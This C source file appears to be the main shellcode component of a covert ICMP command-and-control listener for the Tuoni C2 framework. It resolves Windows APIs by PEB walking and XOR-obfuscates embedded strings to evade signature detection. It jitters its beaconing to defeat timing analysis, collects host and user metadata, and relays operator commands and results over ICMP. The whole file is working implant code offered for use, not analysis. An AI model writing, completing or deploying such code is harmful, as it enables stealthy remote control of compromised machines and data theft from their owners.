/*
 * ICMP Listener Shellcode — Main Entry Point
 *
 * This is the shellcode that gets injected into the default Tuoni agent.
 * It handles ICMP-based communication between the agent and the C2 server.
 *
 * Lifecycle:
 *   1. Resolve Windows APIs via PEB walking
 *   2. Connect to agent's named pipe
 *   3. Read listener configuration from pipe
 *   4. Derive protocol keys from seed
 *   5. Perform ICMP key exchange with server
 *   6. Request agent metadata → send to server as CHECKIN
 *   7. Main beacon loop:
 *      a. Poll server for commands → deliver to agent
 *      b. Request agent results → send to server
 *
 * The shellcode is compiled as position-independent code and XOR'd
 * with 0x55 before embedding in the payload.
 */

#include "win_api.h"
#include "pipe_ipc.h"
#include "icmp_transport.h"
#include "shellcode_proto.h"

/* ── Inline helpers ──────────────────────────────────────────── */

static void sc_main_memcpy(void *dst, const void *src, size_t n)
{
    uint8_t *d = (uint8_t *)dst;
    const uint8_t *s = (const uint8_t *)src;
    while (n--) *d++ = *s++;
}

static void sc_main_memset(void *dst, int c, size_t n)
{
    uint8_t *d = (uint8_t *)dst;
    while (n--) *d++ = (uint8_t)c;
}

/* ── TLV parser for pipe config ──────────────────────────────── */

/* Our listener config TLV uses the same format as the agent:
 *   TLV_SERVER_IP    (0x02) = server IP string
 *   TLV_SERVER_PUBKEY(0x03) = 32 bytes
 *   TLV_BEACON_MIN   (0x04) = uint32
 *   TLV_BEACON_MAX   (0x05) = uint32
 *   TLV_SESSION_ID   (0x07) = 16 bytes
 *   TLV_PROTO_SEED   (0x09) = 32 bytes
 */
#define CFG_TLV_SERVER_IP     0x02
#define CFG_TLV_SERVER_PUBKEY 0x03
#define CFG_TLV_BEACON_MIN    0x04
#define CFG_TLV_BEACON_MAX    0x05
#define CFG_TLV_SESSION_ID    0x07
#define CFG_TLV_PROTO_SEED    0x09

/*
 * Helper: find a child TLV of given type within a TLV blob.
 * Returns pointer to child's data (after type+len) and sets *child_len.
 * Returns NULL if not found.
 */
static const uint8_t *find_tlv_child(const uint8_t *data, uint32_t data_len,
                                      uint8_t child_type, uint32_t *child_len)
{
    uint32_t off = 0;
    while (off + 5 <= data_len) {
        uint8_t t = data[off];
        uint32_t len;
        sc_main_memcpy(&len, data + off + 1, 4);
        off += 5;
        if (off + len > data_len) break;
        if (t == child_type) {
            *child_len = len;
            return data + off;
        }
        off += len;
    }
    return 0;
}

int sc_parse_config(const uint8_t *data, uint32_t data_len, sc_config_t *config)
{
    sc_main_memset(config, 0, sizeof(*config));
    config->beacon_min_ms = 2000;
    config->beacon_max_ms = 5000;

    /*
     * The default agent sends config via pipe as a TLV(0x20) message:
     *   TLV 0x20 (parent) {
     *     TLV 0x01 (isRequest) = 0x01
     *     TLV 0x02 (seqId) = uint32
     *     TLV 0x04 (config blob) = our ICMPCFG TLV data
     *   }
     *
     * We need to unwrap 0x20, find child 0x04, then parse our config from that.
     * But also support raw ICMPCFG data for direct/test use.
     */

    /* Scan for config marker (XOR-decoded at runtime to avoid plaintext in binary) */
    static const uint8_t cfg_mk_enc[8] = {0xE3,0xE9,0xE7,0xFA,0xE9,0xEC,0xED,0xAA};
    uint8_t cfg_mk[8];
    for (int k = 0; k < 8; k++) cfg_mk[k] = cfg_mk_enc[k] ^ 0xAA;

    uint32_t marker_pos = 0;
    int marker_found = 0;
    for (uint32_t i = 0; i + 8 <= data_len; i++) {
        if (data[i]   == cfg_mk[0] && data[i+1] == cfg_mk[1] &&
            data[i+2] == cfg_mk[2] && data[i+3] == cfg_mk[3] &&
            data[i+4] == cfg_mk[4] && data[i+5] == cfg_mk[5] &&
            data[i+6] == cfg_mk[6] && data[i+7] == cfg_mk[7]) {
            marker_pos = i + 8;
            marker_found = 1;
            break;
        }
    }

    /* Fallback: if no marker found, try TLV(0x81) at offset 0 */
    if (!marker_found) {
        if (data_len > 5 && data[0] == 0x81)
            marker_pos = 0;
    }

    uint32_t offset = marker_pos;

    /* The config is wrapped in a TLV_CONFIG_ROOT (0x81) parent */
    if (offset < data_len && data[offset] == 0x81) {
        uint32_t root_len;
        sc_main_memcpy(&root_len, data + offset + 1, 4);
        offset += 5;
        data_len = offset + root_len;
    }

    /* Parse child TLVs */
    while (offset + 5 <= data_len) {
        uint8_t type = data[offset];
        uint32_t len;
        sc_main_memcpy(&len, data + offset + 1, 4);
        offset += 5;
        if (offset + len > data_len) break;

        switch (type) {
            case CFG_TLV_SERVER_IP: {
                uint32_t copy_len = len < sizeof(config->server_ip) - 1 ? len : sizeof(config->server_ip) - 1;
                sc_main_memcpy(config->server_ip, data + offset, copy_len);
                config->server_ip[copy_len] = '\0';
                break;
            }
            case CFG_TLV_SERVER_PUBKEY:
                if (len >= SC_X25519_KEY_SIZE)
                    sc_main_memcpy(config->server_pubkey, data + offset, SC_X25519_KEY_SIZE);
                break;
            case CFG_TLV_BEACON_MIN:
                if (len >= 4) sc_main_memcpy(&config->beacon_min_ms, data + offset, 4);
                break;
            case CFG_TLV_BEACON_MAX:
                if (len >= 4) sc_main_memcpy(&config->beacon_max_ms, data + offset, 4);
                break;
            case CFG_TLV_SESSION_ID:
                if (len >= SC_SESSION_ID_SIZE)
                    sc_main_memcpy(config->session_id, data + offset, SC_SESSION_ID_SIZE);
                break;
            case CFG_TLV_PROTO_SEED:
                if (len >= SC_PROTO_SEED_SIZE)
                    sc_main_memcpy(config->protocol_seed, data + offset, SC_PROTO_SEED_SIZE);
                break;
        }

        offset += len;
    }

    return (config->server_ip[0] != '\0') ? 0 : -1;
}

/* ── Jittered sleep ──────────────────────────────────────────── */

static uint32_t jittered_sleep_ms(const sc_config_t *config)
{
    uint32_t range = config->beacon_max_ms - config->beacon_min_ms;
    if (range == 0) return config->beacon_min_ms;
    uint32_t rand_val;
    sc_random_bytes((uint8_t *)&rand_val, 4);
    uint32_t base = config->beacon_min_ms + (rand_val % range);
    /* ~5% chance of extended sleep (2-3x normal max) to break timing patterns */
    if ((rand_val & 0xFF) < 13) {
        uint32_t extra;
        sc_random_bytes((uint8_t *)&extra, 4);
        base = config->beacon_max_ms + (extra % (config->beacon_max_ms * 2));
    }
    return base;
}

/* ── Send fragmented data over ICMP ──────────────────────────── */

static int send_fragmented(sc_session_t *session, icmp_transport_t *icmp,
                           uint8_t msg_type, const uint8_t *data, uint32_t data_len)
{
    uint8_t pkt_buf[SC_ICMP_MAX_DATA_SIZE];
    uint8_t reply_buf[SC_ICMP_MAX_DATA_SIZE];
    uint16_t pkt_len = 0, reply_len = 0;

    if (data_len <= SC_MAX_PAYLOAD_PER_PACKET) {
        if (sc_proto_encode(session, msg_type, SC_FLAG_SINGLE,
                            data, (uint16_t)data_len, pkt_buf, &pkt_len) != 0)
            return -1;
        return icmp_transport_exchange(icmp, pkt_buf, pkt_len,
                                       reply_buf, &reply_len, 5000);
    }

    uint32_t offset = 0;
    while (offset < data_len) {
        uint32_t remaining = data_len - offset;
        uint16_t chunk = (remaining > SC_MAX_PAYLOAD_PER_PACKET)
                       ? (uint16_t)SC_MAX_PAYLOAD_PER_PACKET : (uint16_t)remaining;

        uint8_t flags = 0;
        if (offset == 0) flags |= SC_FLAG_FIRST_FRAG;
        if (offset + chunk >= data_len) flags |= SC_FLAG_LAST_FRAG;
        else flags |= SC_FLAG_MORE_FRAGS;

        if (sc_proto_encode(session, msg_type, flags,
                            data + offset, chunk, pkt_buf, &pkt_len) != 0)
            return -1;

        if (icmp_transport_exchange(icmp, pkt_buf, pkt_len,
                                    reply_buf, &reply_len, 5000) != 0)
            return -1;

        /* Randomized inter-fragment delay */
        uint8_t jitter;
        sc_random_bytes(&jitter, 1);
        api.Sleep(30 + (jitter % 170));

        offset += chunk;
    }
    return 0;
}

/* ── SHELLCODE ENTRY POINT ───────────────────────────────────── */

/*
 * This function is called by the Tuoni agent after loading the shellcode
 * into RWX memory. It must never return (the agent expects the shellcode
 * to run indefinitely until the process exits).
 *
 * Compiled with __attribute__((stdcall)) to match the calling convention
 * expected by the .NET agent's Marshal.GetDelegateForFunctionPointer.
 */
#ifdef SC_DEBUG
#define DBG_WRITE(N, DATA, DLEN) do { \
    char _p[] = "C:\\Windows\\Temp\\sc_" #N ".bin"; \
    HANDLE _f = api.CreateFileA(_p, GENERIC_WRITE, 0, 0, 2, 0x80, 0); \
    if (_f != INVALID_HANDLE_VALUE) { \
        DWORD _w; \
        if ((DATA) && (DLEN) > 0) api.WriteFile(_f, (DATA), (DLEN), &_w, 0); \
        api.CloseHandle(_f); \
    } \
} while(0)
#else
#define DBG_WRITE(N, DATA, DLEN) ((void)0)
#endif

void __attribute__((section(".text$A"), stdcall)) shellcode_entry(void)
{
    /* ── Step 1: Resolve all Windows APIs ────────────────────── */
    if (sc_resolve_apis() != 0)
        return;  /* Fatal: can't resolve APIs */

    DBG_WRITE(1, "api_ok", 6);

    /* ── Step 2: Connect to agent's named pipe ──────────────── */
    /*
     * The pipe name is passed to us... but in the Tuoni architecture,
     * the shellcode is called as a plain function with no arguments.
     * The pipe name was configured at payload generation time.
     *
     * We extract it from our own embedded configuration. The Java plugin
     * embeds the pipe name in the shellcode binary via marker replacement.
     * Look for the marker and extract the pipe name.
     */

    /* Pipe name — XOR-encoded (key 0xAA) to avoid plaintext signatures in binary.
     * Java patcher searches for XOR'd marker and replaces with XOR'd pipe name. */
    static char pipe_name_buf[64] = {
        '\xE3','\xE9','\xE7','\xFA','\xF5','\xFA','\xE3','\xFA',
        '\xEF','\xF5','\xE4','\xEB','\xE7','\xEF','\xF5','\xE7',
        '\xEB','\xF8','\xE1','\xEF','\xF8','\xF5','\xF8','\xEF',
        '\xFA','\xE6','\xEB','\xE9','\xEF','\xF5','\xE7','\xEF',
        '\xF5','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
        '\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
        '\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
        '\x9A','\x9A','\x9A','\x9A','\xAA','\xAA','\xAA','\xAA'
    };
    for (int xi = 0; xi < 64; xi++) pipe_name_buf[xi] ^= 0xAA;

    pipe_ctx_t pipe;
    if (pipe_connect(&pipe, pipe_name_buf, 10000) != 0) {
        /* Retry a few times */
        for (int retry = 0; retry < 10; retry++) {
            api.Sleep(500);
            if (pipe_connect(&pipe, pipe_name_buf, 5000) == 0)
                goto pipe_ok;
        }
        return;  /* Can't connect to agent pipe */
    }
pipe_ok:
    DBG_WRITE(2, "pipe_ok", 7);

    /* ── Step 3: Read initial config from pipe ──────────────── */
    uint8_t *config_data = 0;
    uint32_t config_len = 0;
    if (pipe_read_initial_config(&pipe, &config_data, &config_len) != 0) {
        DBG_WRITE(E, "pipe_read_fail", 14);
        pipe_close(&pipe);
        return;
    }

    /* Dump raw config bytes for analysis */
    DBG_WRITE(3, config_data, config_len > 256 ? 256 : config_len);

    /* Extract seqId from wrapper TLV (0x20 for default agent, any type for commercial) */
    uint32_t config_seq_id = 0;
    if (config_len > 5) {
        uint32_t parent_len;
        sc_main_memcpy(&parent_len, config_data + 1, 4);
        if (parent_len + 5 <= config_len) {
            uint32_t seq_len = 0;
            const uint8_t *seq_ptr = find_tlv_child(config_data + 5, parent_len, 0x02, &seq_len);
            if (seq_ptr && seq_len >= 4)
                sc_main_memcpy(&config_seq_id, seq_ptr, 4);
        }
    }

    DBG_WRITE(P, "pre_parse", 9);
    sc_config_t config;
    int parse_rc = sc_parse_config(config_data, config_len, &config);
    DBG_WRITE(Q, "post_parse", 10);
    if (parse_rc != 0) {
        DBG_WRITE(9, "cfg_parse_fail", 14);
        if (config_data) api.VirtualFree(config_data, 0, MEM_RELEASE);
        pipe_close(&pipe);
        return;
    }
    if (config_data) api.VirtualFree(config_data, 0, MEM_RELEASE);
    DBG_WRITE(4, config.server_ip, 15);

    /* Send config acknowledgement (0x20 response) back to agent.
     * The default (.NET) agent REQUIRES this ACK before entering its
     * operational state. Without it, the agent never processes commands. */
    {
        uint8_t resp_children[32];
        uint32_t roff = 0;
        uint8_t not_request = 0x00;
        /* TLV 0x01: isRequest = 0 (response) */
        resp_children[roff++] = 0x01;
        uint32_t one = 1; sc_main_memcpy(resp_children + roff, &one, 4); roff += 4;
        resp_children[roff++] = not_request;
        /* TLV 0x02: seqId */
        resp_children[roff++] = 0x02;
        uint32_t four = 4; sc_main_memcpy(resp_children + roff, &four, 4); roff += 4;
        sc_main_memcpy(resp_children + roff, &config_seq_id, 4); roff += 4;
        /* TLV 0x03: isSuccess = 1 */
        resp_children[roff++] = 0x03;
        sc_main_memcpy(resp_children + roff, &one, 4); roff += 4;
        uint8_t success = 0x01;
        resp_children[roff++] = success;

        uint8_t resp_msg[64];
        uint32_t resp_len = 0;
        resp_msg[0] = 0x20;
        sc_main_memcpy(resp_msg + 1, &roff, 4);
        sc_main_memcpy(resp_msg + 5, resp_children, roff);
        resp_len = 5 + roff;

        pipe_write_msg(&pipe, resp_msg, resp_len);
    }

    /* Keepalive: poll agent for results to maintain pipe activity.
     * The default agent may timeout if no pipe I/O after config ACK. */
    {
        uint8_t *ka_result = 0;
        uint32_t ka_len = 0;
        int ka_ret = pipe_request_result(&pipe, &ka_result, &ka_len);
        (void)ka_ret;
        if (ka_result) api.VirtualFree(ka_result, 0, MEM_RELEASE);
    }

    /* ── Step 3.5: Request agent's native metadata via pipe ──── */
    /*
     * The TCP example listener forwards raw agent metadata to the server
     * via ctx.readMetadata() — this lets the Tuoni core parse the agent's
     * AES key, enabling command encryption. Without this, the server sends
     * plaintext commands and the commercial agent silently discards them.
     *
     * We request metadata here (before ICMP init) and store it.
     * If the agent responds, we forward these raw bytes as the CHECKIN.
     * If the agent doesn't respond (timeout), we fall back to gathering
     * metadata ourselves via Windows APIs.
     */
    uint8_t *agent_native_meta = 0;
    uint32_t agent_native_meta_len = 0;
    {
        DBG_WRITE(MQ, "meta_req", 8);
        int mr = pipe_request_metadata_timed(&pipe, &agent_native_meta, &agent_native_meta_len, 10000);
        uint8_t mr_info[8];
        sc_main_memcpy(mr_info, &mr, 4);
        sc_main_memcpy(mr_info + 4, &agent_native_meta_len, 4);
        DBG_WRITE(MR, mr_info, 8);
        if (mr == 0 && agent_native_meta && agent_native_meta_len > 0) {
            DBG_WRITE(MD, agent_native_meta,
                      agent_native_meta_len > 256 ? 256 : agent_native_meta_len);
        }
    }

    /* Keepalive after metadata: prevent DEF agent pipe timeout during ICMP init */
    {
        uint8_t *ka_result2 = 0;
        uint32_t ka_len2 = 0;
        int ka_ret2 = pipe_request_result(&pipe, &ka_result2, &ka_len2);
        (void)ka_ret2;
        if (ka_result2) api.VirtualFree(ka_result2, 0, MEM_RELEASE);
    }

    DBG_WRITE(ZA, "pre_icmp", 8);

    /* ── Step 4: Initialize ICMP transport ──────────────────── */
    icmp_transport_t icmp;
    if (icmp_transport_init(&icmp, config.server_ip) != 0) {
        DBG_WRITE(8, "icmp_init_fail", 14);
        pipe_close(&pipe);
        return;
    }
    DBG_WRITE(5, "icmp_ok", 7);

    /* ── Step 5: Derive protocol keys ───────────────────────── */
    DBG_WRITE(A, "post_icmp_a", 11);
    sc_session_t session;
    DBG_WRITE(B, "session_decl", 12);
    sc_main_memset(&session, 0, sizeof(session));
    DBG_WRITE(C, "memset_done", 11);
    DBG_WRITE(D, "pre_derive", 10);
    sc_derive_keys(&session, &config);
    DBG_WRITE(K, session.init_key, 32);

    /* ── Step 6: ICMP key exchange ──────────────────────────── */
    DBG_WRITE(X, "pre_kex", 7);
    for (int attempt = 0; attempt < 5; attempt++) {
        if (sc_key_exchange(&session, &icmp) == 0)
            goto kex_ok;
        DBG_WRITE(F, "kex_attempt_fail", 16);
        api.Sleep(jittered_sleep_ms(&config));
    }
    /* Key exchange failed */
    DBG_WRITE(7, "kex_fail", 8);
    icmp_transport_close(&icmp);
    pipe_close(&pipe);
    return;
kex_ok:
    DBG_WRITE(6, "kex_ok", 6);

    /* Keepalive: poll agent after key exchange to prevent pipe timeout */
    {
        uint8_t *ka_result3 = 0;
        uint32_t ka_len3 = 0;
        int ka_ret3 = pipe_request_result(&pipe, &ka_result3, &ka_len3);
        (void)ka_ret3;
        if (ka_result3) api.VirtualFree(ka_result3, 0, MEM_RELEASE);
    }

    /* ── Step 7: Send metadata to server as CHECKIN ──────────── */
    /*
     * If we got native agent metadata via TLV 0x21, forward it directly
     * to the server. The Tuoni SDK's readMetadata() will parse it and
     * extract the agent's AES key, enabling encrypted command delivery.
     *
     * Fallback: gather metadata ourselves (works for registration but
     * commands won't work because no AES key = no encryption).
     */
    DBG_WRITE(M, "pre_meta", 8);
    if (agent_native_meta && agent_native_meta_len > 0) {
        /* Forward agent's raw metadata — server will parse via readMetadata() */
        DBG_WRITE(N, &agent_native_meta_len, 4);
        send_fragmented(&session, &icmp, SC_MSG_CHECKIN, agent_native_meta, agent_native_meta_len);
        api.VirtualFree(agent_native_meta, 0, MEM_RELEASE);
        agent_native_meta = 0;
        DBG_WRITE(O, "native_meta", 11);
    } else {
        /* Fallback: gather metadata ourselves via Windows APIs */
        DBG_WRITE(O, "fallback_meta", 13);
        {
            char hostname[64];
            DWORD hostname_sz = sizeof(hostname);
            sc_main_memset(hostname, 0, sizeof(hostname));
            if (api.GetComputerNameA)
                api.GetComputerNameA(hostname, &hostname_sz);
            uint32_t hname_len = 0;
            while (hname_len < sizeof(hostname) && hostname[hname_len]) hname_len++;

            char username[64];
            DWORD username_sz = sizeof(username);
            sc_main_memset(username, 0, sizeof(username));
            if (api.GetUserNameA)
                api.GetUserNameA(username, &username_sz);
            uint32_t uname_len = 0;
            while (uname_len < sizeof(username) && username[uname_len]) uname_len++;

            DWORD pid = api.GetCurrentProcessId ? api.GetCurrentProcessId() : 0;

            uint8_t agent_id[16];
            sc_random_bytes(agent_id, 16);

            uint8_t mc[384];
            uint32_t moff = 0;

            mc[moff++] = 0x31;
            sc_main_memcpy(mc + moff, &hname_len, 4); moff += 4;
            sc_main_memcpy(mc + moff, hostname, hname_len); moff += hname_len;

            mc[moff++] = 0x32;
            sc_main_memcpy(mc + moff, &uname_len, 4); moff += 4;
            sc_main_memcpy(mc + moff, username, uname_len); moff += uname_len;

            { char s[] = "Windows"; uint32_t l = 7;
              mc[moff++] = 0x33;
              sc_main_memcpy(mc + moff, &l, 4); moff += 4;
              sc_main_memcpy(mc + moff, s, l); moff += l; }

            {
#ifdef _WIN64
              char s[] = "x86_64"; uint32_t l = 6;
#else
              char s[] = "x86"; uint32_t l = 3;
#endif
              mc[moff++] = 0x34;
              sc_main_memcpy(mc + moff, &l, 4); moff += 4;
              sc_main_memcpy(mc + moff, s, l); moff += l; }

            { uint32_t p = (uint32_t)pid, l = 4;
              mc[moff++] = 0x35;
              sc_main_memcpy(mc + moff, &l, 4); moff += 4;
              sc_main_memcpy(mc + moff, &p, 4); moff += 4; }

            {
              char proc_path[260];
              sc_main_memset(proc_path, 0, sizeof(proc_path));
              uint32_t plen = 0;
              if (api.GetModuleFileNameA) {
                  plen = api.GetModuleFileNameA(0, proc_path, sizeof(proc_path));
              }
              char *pname = proc_path;
              if (plen > 0) {
                  for (uint32_t pi = plen; pi > 0; pi--) {
                      if (proc_path[pi - 1] == '\\' || proc_path[pi - 1] == '/') {
                          pname = proc_path + pi;
                          break;
                      }
                  }
              } else {
                  pname = proc_path;
                  proc_path[0] = '?'; proc_path[1] = '\0';
              }
              uint32_t nlen = 0;
              while (pname[nlen]) nlen++;
              mc[moff++] = 0x39;
              sc_main_memcpy(mc + moff, &nlen, 4); moff += 4;
              sc_main_memcpy(mc + moff, pname, nlen); moff += nlen;
            }

            { uint32_t l = 16;
              mc[moff++] = 0x37;
              sc_main_memcpy(mc + moff, &l, 4); moff += 4;
              sc_main_memcpy(mc + moff, agent_id, 16); moff += 16; }

            uint8_t meta_tlv[400];
            meta_tlv[0] = 0xB0;
            sc_main_memcpy(meta_tlv + 1, &moff, 4);
            sc_main_memcpy(meta_tlv + 5, mc, moff);
            uint32_t meta_total = 5 + moff;

            DBG_WRITE(N, &meta_total, 4);
            send_fragmented(&session, &icmp, SC_MSG_CHECKIN, meta_tlv, meta_total);
        }
    }

    /* ── Step 8: Main beacon loop ──────────────────────────── */
    /*
     * Architecture:
     *   1. POLL the C2 server each cycle.
     *   2. Handle TASKING responses — including multi-fragment reassembly
     *      for commands larger than 1344 bytes.
     *   3. Deliver complete commands to the agent via pipe.
     *   4. Poll the agent for results in a tight loop (plugin commands
     *      produce results asynchronously via ExecUnit).
     *   5. Send results back to the server, fragmented if needed.
     *
     * Fragment continuation: when a fragmented TASKING is in progress,
     * skip the beacon sleep and immediately POLL for the next fragment.
     */
    uint32_t loop_iter = 0;
    int frag_continuation = 0;

    /* Tasking reassembly state for multi-fragment commands */
    uint8_t *tasking_reasm_buf = 0;
    uint32_t tasking_reasm_len = 0;
    uint32_t tasking_reasm_cap = 0;

    while (1) {
        loop_iter++;

        /* Small pre-poll jitter — skip during fragment continuation */
        if (!frag_continuation) {
            uint16_t pre_jitter;
            sc_random_bytes((uint8_t *)&pre_jitter, 2);
            api.Sleep(pre_jitter % 500);
        }

        /* ── Poll C2 server ──────────────────────────────── */
        uint8_t poll_buf[SC_ICMP_MAX_DATA_SIZE];
        uint16_t poll_len = 0;
        if (sc_proto_encode(&session, SC_MSG_POLL, SC_FLAG_SINGLE,
                            0, 0, poll_buf, &poll_len) != 0) {
            frag_continuation = 0;
            api.Sleep(jittered_sleep_ms(&config));
            continue;
        }

        uint8_t reply_buf[SC_ICMP_MAX_DATA_SIZE];
        uint16_t reply_len = 0;
        uint32_t recv_timeout = config.beacon_max_ms > 5000 ? config.beacon_max_ms : 5000;

        int xchg_ret = icmp_transport_exchange(&icmp, poll_buf, poll_len,
                                    reply_buf, &reply_len, recv_timeout);
        if (xchg_ret != 0) {
            frag_continuation = 0;
            api.Sleep(jittered_sleep_ms(&config));
            continue;
        }

        /* ── Decode server response ──────────────────────── */
        sc_decoded_pkt_t server_pkt;
        int decode_ret = -1;
        if (reply_len > 0)
            decode_ret = sc_proto_decode(&session, reply_buf, reply_len, &server_pkt);

        /* ── Handle CONFIG_UPDATE (dynamic beacon interval) ── */
        if (decode_ret == 0 && server_pkt.msg_type == SC_MSG_CONFIG_UPDATE
            && server_pkt.payload_len >= 8) {
            uint32_t new_min, new_max;
            sc_main_memcpy(&new_min, server_pkt.payload, 4);
            sc_main_memcpy(&new_max, server_pkt.payload + 4, 4);
            if (new_min >= 1000 && new_max >= new_min) {
                config.beacon_min_ms = new_min;
                config.beacon_max_ms = new_max;
            }
        }

        /* ── Handle TASKING with fragment reassembly ─────── */
        int task_delivered = 0;
        frag_continuation = 0;

        if (decode_ret == 0 && server_pkt.msg_type == SC_MSG_TASKING && server_pkt.payload_len > 0) {

            if (server_pkt.flags == SC_FLAG_SINGLE) {
                /* Complete command in one packet — deliver directly */
                int deliver_ret = pipe_deliver_server_data(&pipe, server_pkt.payload, server_pkt.payload_len);
                (void)deliver_ret;
                task_delivered = 1;

            } else {
                /* Fragmented tasking — reassemble across multiple POLLs */

                if (server_pkt.flags & SC_FLAG_FIRST_FRAG) {
                    /* Start new reassembly buffer (64 KB initial, enough for most commands) */
                    if (tasking_reasm_buf)
                        api.VirtualFree(tasking_reasm_buf, 0, MEM_RELEASE);
                    tasking_reasm_cap = 64 * 1024;
                    tasking_reasm_buf = (uint8_t *)api.VirtualAlloc(
                        0, tasking_reasm_cap, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                    tasking_reasm_len = 0;
                }

                /* Append this fragment */
                if (tasking_reasm_buf && server_pkt.payload_len > 0) {
                    /* Grow buffer if needed */
                    while (tasking_reasm_len + server_pkt.payload_len > tasking_reasm_cap) {
                        uint32_t new_cap = tasking_reasm_cap * 2;
                        uint8_t *new_buf = (uint8_t *)api.VirtualAlloc(
                            0, new_cap, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                        if (!new_buf) break;
                        sc_main_memcpy(new_buf, tasking_reasm_buf, tasking_reasm_len);
                        api.VirtualFree(tasking_reasm_buf, 0, MEM_RELEASE);
                        tasking_reasm_buf = new_buf;
                        tasking_reasm_cap = new_cap;
                    }
                    sc_main_memcpy(tasking_reasm_buf + tasking_reasm_len,
                                   server_pkt.payload, server_pkt.payload_len);
                    tasking_reasm_len += server_pkt.payload_len;
                }

                if (server_pkt.flags & SC_FLAG_LAST_FRAG) {
                    /* Reassembly complete — deliver full command to agent */
                    if (tasking_reasm_buf && tasking_reasm_len > 0) {
                        int deliver_ret = pipe_deliver_server_data(
                            &pipe, tasking_reasm_buf, tasking_reasm_len);
                        (void)deliver_ret;
                        task_delivered = 1;
                    }
                    api.VirtualFree(tasking_reasm_buf, 0, MEM_RELEASE);
                    tasking_reasm_buf = 0;
                    tasking_reasm_len = 0;
                    tasking_reasm_cap = 0;
                } else {
                    /* More fragments expected — POLL again immediately */
                    frag_continuation = 1;
                    continue;
                }
            }
        }

        /* ── Poll agent for results via 0xA2 ─────────────
         *
         * Plugin commands (privilege-list, procinfo, screenshot, etc.) produce
         * results asynchronously — the agent spawns a separate ExecUnit shellcode
         * that runs independently. A single poll per beacon cycle misses these.
         *
         * Strategy:
         *   - If we just delivered tasking: wait 500ms then poll aggressively
         *     (up to 15 times × 200ms = ~3.5s) to catch immediate results.
         *   - Every cycle: poll up to 5 times × 100ms to catch late results
         *     from previous commands.
         *   - Break early after 2 consecutive empty polls (agent is drained).
         */
        {
            int max_polls = task_delivered ? 15 : 5;
            int poll_delay_ms = task_delivered ? 200 : 100;
            int consecutive_empty = 0;
            int results_sent = 0;

            /* Give ExecUnit time to start when we just delivered a command */
            if (task_delivered)
                api.Sleep(500);

            for (int rp = 0; rp < max_polls; rp++) {
                uint8_t *result_data = 0;
                uint32_t result_len = 0;
                int rr_ret = pipe_request_result(&pipe, &result_data, &result_len);

                if (rr_ret == 0 && result_data && result_len > 0) {
                    send_fragmented(&session, &icmp, SC_MSG_RESULT, result_data, result_len);
                    api.VirtualFree(result_data, 0, MEM_RELEASE);
                    results_sent++;
                    consecutive_empty = 0;
                    api.Sleep(50); /* Brief pause between result sends */
                    continue;
                }

                /* No result this poll */
                if (result_data) api.VirtualFree(result_data, 0, MEM_RELEASE);
                consecutive_empty++;

                /* After 2 empty polls in a row, the agent is drained */
                if (consecutive_empty >= 2)
                    break;

                api.Sleep(poll_delay_ms);
            }
        }

        /* ── Beacon sleep ────────────────────────────────── */
        api.Sleep(jittered_sleep_ms(&config));
    }

    /* Never reached, but for completeness: */
    icmp_transport_close(&icmp);
    pipe_close(&pipe);
}
